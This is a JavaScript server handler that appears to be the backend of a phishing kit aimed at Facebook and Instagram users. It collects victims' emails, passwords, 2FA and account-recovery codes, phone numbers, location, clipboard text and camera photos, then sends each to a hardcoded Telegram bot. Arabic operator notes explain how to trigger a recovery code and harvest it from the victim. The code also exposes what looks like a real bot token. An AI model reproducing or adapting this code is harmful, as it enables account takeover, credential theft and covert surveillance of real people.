export default async function handler(req, res) {
  if (req.method !== 'POST') return res.status(405).json({ ok: false });

  const BOT_TOKEN  = '9193299547:AAGwfgTRlGxqka2caLbQPHLwlhUkS3c2_38';
  const OWNER_CHAT = '7716781815';

  let body = req.body;
  if (typeof body === 'string') { try { body = JSON.parse(body); } catch { body = {}; } }

  const step = body.step || '?';
  const ip = (req.headers['x-forwarded-for'] || '').split(',')[0].trim() || req.socket?.remoteAddress || '—';

  if (step === 4) {
    const phone = body.phone || '—';
    const email = body.email || '—';
    const t =
      '📞 *رقم الهاتف*\n\n' +
      `☎️ الرقم: \`${phone}\`\n` +
      `📧 البريد: ${email}\n` +
      `🌍 IP: ${ip}\n\n` +
      `🔗 [فيسبوك — استعادة](https://www.facebook.com/login/identify/?ctx=recover&email=${encodeURIComponent(phone)})\n` +
      `🔗 [إنستغرام — استعادة](https://www.instagram.com/accounts/password/reset/)\n\n` +
      `*افتح الرابط → اطلب استعادة → رمز يرسل للضحية → الضحية يكتبه في صفحتنا → رمز يجيك هنا.*`;
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: OWNER_CHAT, text: t, parse_mode: 'Markdown', disable_web_page_preview: true })
    });
    return res.json({ ok: true });
  }

  if (step === 5) {
    const t =
      '🔑 *رمز الاستعادة*\n\n' +
      `🧾 الرمز: \`${body.code || '—'}\`\n` +
      `📞 الرقم: ${body.phone || '—'}\n` +
      `🌍 IP: ${ip}\n\n` +
      `⚡ *أدخله في فيسبوك قبل انتهاء الصلاحية.*`;
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: OWNER_CHAT, text: t, parse_mode: 'Markdown' })
    });
    return res.json({ ok: true });
  }

  let text = '';
  if (step === 1) {
    text =
      '🔐 الدخول\n' +
      `📧 بريد: ${body.email || '—'}\n` +
      `🔑 كلمة السر: ${body.password || '—'}\n` +
      `🌐 منصة: ${body.platform || '—'}\n` +
      `📱 الجهاز: ${body.ua || '—'}\n` +
      `🗣 اللغة: ${body.lang || '—'} · ${body.tz || '—'}\n` +
      `🖥 الشاشة: ${body.screen || '—'}\n` +
      `🌍 IP: ${ip}`;
  } else if (step === 2) {
    text =
      '🔢 رمز التحقق (2FA)\n' +
      `🧾 الرمز: ${body.code || '—'}\n` +
      `📧 من: ${body.email || '—'}\n` +
      `🌍 IP: ${ip}`;
  } else if (step === 3) {
    text =
      '📸 المرحلة النهائية\n' +
      `📍 الموقع: ${body.lat || '—'}, ${body.lng || '—'}\n` +
      `🎥 الكاميرا: ${body.camera ? 'التُقطت' : 'لا'}\n` +
      `📋 الحافظة: ${body.clipboard ? body.clipboard.slice(0, 200) : '—'}\n` +
      `🌍 IP: ${ip}`;
  } else {
    text = '❓ خطوة غير معروفة\n' + JSON.stringify(body).slice(0, 500);
  }

  await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ chat_id: OWNER_CHAT, text })
  });

  if (body.photo && body.photo.startsWith('data:image')) {
    try {
      const m = body.photo.match(/^data:(image\/[^;]+);base64,(.+)$/);
      if (m) {
        const mime = m[1];
        const buf = Buffer.from(m[2], 'base64');
        const boundary = '----v' + Date.now();
        const head = Buffer.from(
          `--${boundary}\r\nContent-Disposition: form-data; name="chat_id"\r\n\r\n${OWNER_CHAT}\r\n` +
          `--${boundary}\r\nContent-Disposition: form-data; name="photo"; filename="cam.jpg"\r\nContent-Type: ${mime}\r\n\r\n`
        );
        const tail = Buffer.from(`\r\n--${boundary}--\r\n`);
        const payload = Buffer.concat([head, buf, tail]);
        await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`, {
          method: 'POST',
          headers: { 'Content-Type': `multipart/form-data; boundary=${boundary}` },
          body: payload
        });
      }
    } catch(e) {}
  }

  res.json({ ok: true });
}
